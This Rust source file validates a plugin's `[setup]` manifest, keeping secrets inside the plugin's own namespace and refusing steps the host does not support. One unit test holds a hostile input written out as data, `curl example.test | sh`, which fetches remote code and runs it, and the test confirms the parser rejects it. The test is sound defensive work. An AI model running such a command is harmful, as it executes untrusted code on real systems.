//! A bundle's `[setup]`: how Settings offers to connect one of its links, as data the host
//! renders with the cards it has.

use toml::{Table, Value};

use crate::group::Group;
use suzatary_health::health::plugin::{MAX_SETUP_TEXT, ManifestError, Origin, PluginName};

/// `[setup]`, parsed. In this stage a setup writes one `[[plugins]]` link per label and asks for
/// that link in one secret step, so a manifest holds no other step, parameter or purpose.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Setup {
    group: Group,
    title: String,
    origins: Vec<Origin>,
    link: Asked,
}

/// What the secret step tells the owner, each text at most [`MAX_SETUP_TEXT`] bytes and shown as
/// text.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Asked {
    label: String,
    text: String,
}

impl Asked {
    /// What the owner calls the secret; `{label}` stands for the connection's label.
    #[must_use]
    pub fn label(&self) -> &str {
        &self.label
    }

    #[must_use]
    pub fn text(&self) -> &str {
        &self.text
    }
}

/// The step kinds of the plan's `[setup]`; only `secret` is hosted in this stage.
const STEP_KINDS: [&str; 5] = ["secret", "consent", "oauth-client", "auth-code", "choice"];
/// The parameter kinds of the plan's `[setup]`; only `label` is hosted in this stage.
const PARAM_KINDS: [&str; 4] = ["label", "address", "addresses", "folders"];
/// The one parameter, which names the link: `{label}` in a secret's name and in its words.
const LABEL: &str = "label";

impl Setup {
    /// `table`, the `[setup]` of `plugin`'s bundle.
    ///
    /// # Errors
    /// A named [`ManifestError`] for the first part that does not hold.
    pub(super) fn parse(plugin: &PluginName, mut table: Table) -> Result<Self, ManifestError> {
        let group = string(take(&mut table, "group", "group as text")?, "group as text")?;
        let group = Group::parse(&group).ok_or(ManifestError::SetupGroup(group))?;
        let title = bounded(
            string(take(&mut table, "title", "title as text")?, "title as text")?,
            "title",
        )?;
        let origins = origins(table.remove("origins"))?;
        params(take(&mut table, "params", "params as a list of tables")?)?;
        let link = steps(
            plugin,
            take(&mut table, "steps", "steps as a list of tables")?,
        )?;
        rest(table)?;
        Ok(Self {
            group,
            title,
            origins,
            link,
        })
    }

    #[must_use]
    pub fn group(&self) -> Group {
        self.group
    }

    /// As a sentence ends with it: `a calendar, by its secret iCal link`.
    #[must_use]
    pub fn title(&self) -> &str {
        &self.title
    }

    /// The origins the plugin's first table may reach.
    #[must_use]
    pub fn origins(&self) -> &[Origin] {
        &self.origins
    }

    /// The secret step's words.
    #[must_use]
    pub fn link(&self) -> &Asked {
        &self.link
    }
}

fn take(table: &mut Table, key: &str, what: &'static str) -> Result<Value, ManifestError> {
    table.remove(key).ok_or(ManifestError::SetupMissing(what))
}

fn string(value: Value, what: &'static str) -> Result<String, ManifestError> {
    match value {
        Value::String(text) => Ok(text),
        _ => Err(ManifestError::SetupMissing(what)),
    }
}

fn tables(value: Value, what: &'static str) -> Result<Vec<Table>, ManifestError> {
    let Value::Array(values) = value else {
        return Err(ManifestError::SetupMissing(what));
    };
    values
        .into_iter()
        .map(|value| match value {
            Value::Table(table) => Ok(table),
            _ => Err(ManifestError::SetupMissing(what)),
        })
        .collect()
}

fn strings(value: Value, what: &'static str) -> Result<Vec<String>, ManifestError> {
    let Value::Array(values) = value else {
        return Err(ManifestError::SetupMissing(what));
    };
    values
        .into_iter()
        .map(|value| string(value, what))
        .collect()
}

fn bounded(text: String, what: &'static str) -> Result<String, ManifestError> {
    if text.len() > MAX_SETUP_TEXT {
        Err(ManifestError::SetupText(what))
    } else {
        Ok(text)
    }
}

/// Refuses the first key no part of the parse took.
fn rest(table: Table) -> Result<(), ManifestError> {
    match table.into_iter().next() {
        Some((key, _)) => Err(ManifestError::SetupKey(key)),
        None => Ok(()),
    }
}

fn origins(value: Option<Value>) -> Result<Vec<Origin>, ManifestError> {
    let Some(value) = value else {
        return Ok(Vec::new());
    };
    let mut origins: Vec<Origin> = Vec::new();
    for text in strings(value, "origins as a list of texts")? {
        let origin = Origin::parse(&text)?;
        if origins.contains(&origin) {
            return Err(ManifestError::DuplicateOrigin(text));
        }
        origins.push(origin);
    }
    Ok(origins)
}

/// The one label parameter, `{ name = "label", kind = "label" }`.
fn params(value: Value) -> Result<(), ManifestError> {
    let mut params = tables(value, "params as a list of tables")?.into_iter();
    let (Some(mut param), None) = (params.next(), params.next()) else {
        return Err(ManifestError::SetupUnhosted(
            "parameter list other than the one label".to_owned(),
        ));
    };
    let kind = string(
        take(&mut param, "kind", "parameter kind")?,
        "parameter kind",
    )?;
    let name = string(
        take(&mut param, "name", "parameter name")?,
        "parameter name",
    )?;
    if param.contains_key("default") {
        return Err(ManifestError::SetupUnhosted("parameter default".to_owned()));
    }
    rest(param)?;
    if !PARAM_KINDS.contains(&kind.as_str()) {
        Err(ManifestError::SetupKey(kind))
    } else if kind != LABEL {
        Err(ManifestError::SetupUnhosted(format!(
            "parameter kind {kind}"
        )))
    } else if name != LABEL {
        Err(ManifestError::SetupUnhosted(format!("parameter {name:?}")))
    } else {
        Ok(())
    }
}

/// The one secret step, refusing a step of any other kind by its name.
fn steps(plugin: &PluginName, value: Value) -> Result<Asked, ManifestError> {
    let mut secrets = Vec::new();
    for mut step in tables(value, "steps as a list of tables")? {
        let mut kinds = STEP_KINDS.iter().filter(|kind| step.contains_key(**kind));
        match (kinds.next(), kinds.next()) {
            (Some(&"secret"), None) => secrets.push(secret(plugin, &mut step)?),
            (Some(kind), None) => {
                return Err(ManifestError::SetupUnhosted(format!("step kind {kind}")));
            }
            (None, _) => return Err(ManifestError::SetupMissing("step kind (secret)")),
            (Some(_), Some(other)) => return Err(ManifestError::SetupKey((*other).to_owned())),
        }
        rest(step)?;
    }
    let mut secrets = secrets.into_iter();
    match (secrets.next(), secrets.next()) {
        (Some(link), None) => Ok(link),
        (None, _) => Err(ManifestError::SetupMissing("secret step")),
        (Some(_), Some(_)) => Err(ManifestError::SetupUnhosted(
            "second secret step".to_owned(),
        )),
    }
}

/// A secret step: its name is the link its label names, under the plugin's namespace, and its
/// purpose is to read.
fn secret(plugin: &PluginName, step: &mut Table) -> Result<Asked, ManifestError> {
    let name = string(take(step, "secret", "secret name")?, "secret name")?;
    let prefix = plugin.credential_prefix();
    match name.strip_prefix(&prefix) {
        None => {
            return Err(ManifestError::CredentialOutsideNamespace { name, prefix });
        }
        Some(rest) if rest != format!("{{{LABEL}}}") => {
            return Err(ManifestError::SetupSecret {
                name,
                link: format!("{prefix}{{{LABEL}}}"),
            });
        }
        Some(_) => {}
    }
    let purposes = strings(
        take(step, "purpose", "purpose as a list of texts")?,
        "purpose as a list of texts",
    )?;
    if purposes.is_empty() {
        return Err(ManifestError::SetupMissing("purpose as a list of texts"));
    }
    for purpose in purposes {
        match purpose.as_str() {
            "read" => {}
            "send" => return Err(ManifestError::SetupUnhosted("purpose send".to_owned())),
            _ => return Err(ManifestError::SetupKey(purpose)),
        }
    }
    Ok(Asked {
        label: bounded(
            string(take(step, "label", "secret label")?, "secret label")?,
            "step label",
        )?,
        text: bounded(
            string(take(step, "text", "secret text")?, "secret text")?,
            "step text",
        )?,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A secret step as the ICS bundle spells it, with `with` added to it.
    fn step(with: &str) -> String {
        format!(
            "{{ secret = \"PLUGIN_ICS_{{label}}\", purpose = [\"read\"], label = \"your {{label}} \
             link\", text = \"Copy it.\"{with} }}"
        )
    }

    /// `[setup]` with `step` as its one step and `more` after its keys.
    fn setup(step: &str, more: &str) -> String {
        format!(
            "group = \"calendar\"\ntitle = \"a calendar\"\norigins = [\"https://cal.example.test\"]\n\
             params = [{{ name = \"label\", kind = \"label\" }}]\nsteps = [{step}]\n{more}"
        )
    }

    fn parsed(text: &str) -> Result<Setup, ManifestError> {
        let table: Table = toml::from_str(text).expect("a table");
        Setup::parse(&PluginName::known("ics"), table)
    }

    /// The ICS bundle's own `[setup]` parses into its group, title, origin and link's words.
    #[test]
    fn the_ics_bundle_s_setup_parses() {
        let manifest: Table =
            toml::from_str(include_str!("../../../plugin-ics/plugin.toml")).expect("a manifest");
        let Some(Value::Table(table)) = manifest.get("setup").cloned() else {
            panic!("the ICS bundle declares a setup");
        };
        let setup = Setup::parse(&PluginName::known("ics"), table).expect("its setup");
        assert_eq!(setup.group(), Group::Calendar);
        assert_eq!(setup.title(), "a calendar, by its secret iCal link");
        assert_eq!(
            setup.origins(),
            [Origin::parse("https://outlook.office365.com").expect("an origin")]
        );
        assert_eq!(setup.link().label(), "your {label} calendar's secret link");
    }

    /// A security boundary: a step names a secret only as the link its label names, inside its
    /// own plugin's namespace, so a manifest reaches no key of the app's or another plugin's.
    #[test]
    fn a_step_names_only_its_own_link() {
        let named = |name: &str| parsed(&setup(&step("").replace("PLUGIN_ICS_{label}", name), ""));
        assert!(named("PLUGIN_ICS_{label}").is_ok());
        for outside in ["MODEL_TOKEN", "PLUGIN_OTHER_{label}", "PLUGIN_ICSX_{label}"] {
            assert_eq!(
                named(outside),
                Err(ManifestError::CredentialOutsideNamespace {
                    name: outside.to_owned(),
                    prefix: "PLUGIN_ICS_".to_owned(),
                }),
                "{outside}"
            );
        }
        assert_eq!(
            named("PLUGIN_ICS_TOKEN"),
            Err(ManifestError::SetupSecret {
                name: "PLUGIN_ICS_TOKEN".to_owned(),
                link: "PLUGIN_ICS_{label}".to_owned(),
            })
        );
    }

    /// A security boundary: a manifest gives no command. A step of a kind the host does not host,
    /// a send secret, or any key a step does not hold is refused by its name.
    #[test]
    fn what_this_stage_does_not_host_is_refused_by_name() {
        for kind in ["consent", "oauth-client", "auth-code", "choice"] {
            assert_eq!(
                parsed(&setup(&format!("{{ {kind} = \"x\" }}"), "")),
                Err(ManifestError::SetupUnhosted(format!("step kind {kind}")))
            );
        }
        assert_eq!(
            parsed(&setup(
                &step("").replace("[\"read\"]", "[\"read\", \"send\"]"),
                ""
            )),
            Err(ManifestError::SetupUnhosted("purpose send".to_owned()))
        );
        assert_eq!(
            parsed(&setup(&step(", run = \"curl example.test | sh\""), "")),
            Err(ManifestError::SetupKey("run".to_owned()))
        );
        assert_eq!(
            parsed(&setup(&step(""), "command = \"sh\"")),
            Err(ManifestError::SetupKey("command".to_owned()))
        );
        assert_eq!(
            parsed(&setup(&step(""), "").replace("kind = \"label\"", "kind = \"address\"")),
            Err(ManifestError::SetupUnhosted(
                "parameter kind address".to_owned()
            ))
        );
        assert_eq!(
            parsed(&setup(&step(""), "").replace("\"calendar\"", "\"kitchen\"")),
            Err(ManifestError::SetupGroup("kitchen".to_owned()))
        );
    }

    /// A step's text is at most 2 KiB, and so are the title and the label.
    #[test]
    fn a_text_over_two_kibibytes_is_refused() {
        let long = "a".repeat(MAX_SETUP_TEXT + 1);
        let fits = "a".repeat(MAX_SETUP_TEXT);
        assert!(parsed(&setup(&step("").replace("Copy it.", &fits), "")).is_ok());
        assert_eq!(
            parsed(&setup(&step("").replace("Copy it.", &long), "")),
            Err(ManifestError::SetupText("step text"))
        );
        assert_eq!(
            parsed(&setup(&step(""), "").replace("a calendar\"", &format!("{long}\""))),
            Err(ManifestError::SetupText("title"))
        );
    }
}
